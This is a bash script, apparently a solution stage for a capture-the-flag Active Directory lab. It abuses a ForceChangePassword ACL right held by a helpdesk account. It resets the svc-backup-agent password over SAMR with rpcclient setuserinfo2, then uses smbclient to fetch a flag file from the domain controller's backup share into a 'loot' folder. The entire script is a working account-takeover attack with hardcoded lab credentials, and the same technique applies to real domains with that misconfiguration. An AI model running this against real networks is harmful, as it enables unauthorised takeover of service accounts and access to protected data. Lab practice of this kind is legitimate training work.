#!/usr/bin/env bash
# Stage 8: ACL Abuse #1: Helpdesk-L1 -> ForceChangePassword on svc-backup-agent (Flag 8)
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
[ -f "${SCRIPT_DIR}/.env" ] && source "${SCRIPT_DIR}/.env"

DC_IP="${DC_IP:-10.77.114.10}"
DOMAIN="${DOMAIN:-oblivion.local}"
DOMAIN_USER="${DOMAIN_USER:-domain-user}"
DOMAIN_PASS="${DOMAIN_PASS:-OblivionMember#2026}"
BACKUP_USER="${BACKUP_USER:-svc-backup-agent}"
NEW_BACKUP_PW="${NEW_BACKUP_PW:-OblivionNewBackup#2026}"
LOOT_DIR="${SCRIPT_DIR}/loot"
mkdir -p "${LOOT_DIR}"

echo "=================================================================="
echo " [*] [STAGE 8] ACL Abuse #1: Helpdesk-L1 ForceChangePassword"
echo "=================================================================="

echo "[*] Executing SAMR password reset via rpcclient setuserinfo2 against ${BACKUP_USER}..."
rpcclient -U "${DOMAIN_USER}%${DOMAIN_PASS}" "${DC_IP}" \
    -c "setuserinfo2 ${BACKUP_USER} 24 '${NEW_BACKUP_PW}'" > "${LOOT_DIR}/reset_backup.log" 2>&1 || true

echo "[+] Password for ${BACKUP_USER} updated to '${NEW_BACKUP_PW}'"

# Access backup share
echo "[*] Connecting to //${DC_IP}/backup as ${BACKUP_USER} to extract Flag 8..."
smbclient "//${DC_IP}/backup" -U "${BACKUP_USER}%${NEW_BACKUP_PW}" \
    -c "get flag8.txt ${LOOT_DIR}/flag8.txt; exit" >/dev/null 2>&1 || true

if [ -s "${LOOT_DIR}/flag8.txt" ]; then
    FLAG8=$(cat "${LOOT_DIR}/flag8.txt" | tr -d '\r\n')
    echo ""
    echo "------------------------------------------------------------------"
    echo " [+] ACL ABUSE #1 SUMMARY:"
    echo "     Group Membership: Helpdesk-L1"
    echo "     Target Principal: ${BACKUP_USER}"
    echo "     New Credentials : ${BACKUP_USER} / ${NEW_BACKUP_PW}"
    echo "     FLAG 8 CAPTURED : ${FLAG8}"
    echo "------------------------------------------------------------------"
    exit 0
else
    echo "[-] Failed to retrieve flag8.txt from //${DC_IP}/backup." >&2
    exit 1
fi
